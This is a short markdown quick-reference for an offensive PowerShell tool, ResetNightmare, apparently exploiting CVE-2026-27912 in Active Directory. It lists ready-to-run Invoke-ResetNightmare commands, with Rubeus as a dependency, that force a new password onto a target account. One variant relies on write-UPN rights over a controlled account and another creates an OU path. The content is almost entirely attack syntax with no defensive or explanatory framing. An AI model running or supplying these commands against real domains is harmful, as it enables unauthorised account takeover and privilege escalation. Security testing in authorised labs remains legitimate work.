# ResetNightmare CVE-2026-27912 — syntax quickref

Priv: 🟡 cred (write-UPN on a controlled account) · See `README.md` for the attack flow diagram and OU-create variant.

PowerShell + ActiveDirectory module + `Rubeus.exe` beside script.

```powershell
. .\ResetNightmare.ps1
Get-Help Invoke-ResetNightmare -Full

Invoke-ResetNightmare `
    -TargetAccount USER `
    -TargetNewPassword 'NewP@ssw0rd!' `
    -UPNUser CONTROLLED `
    -UPNUserPassword 'CtrlP@ss!'

# OU-create variant (no pre-existing controlled account)
Invoke-ResetNightmare -TargetAccount USER -TargetNewPassword 'NewP@ssw0rd!' `
    -CreateNewPath "OU=Users,DC=lab,DC=local"
```
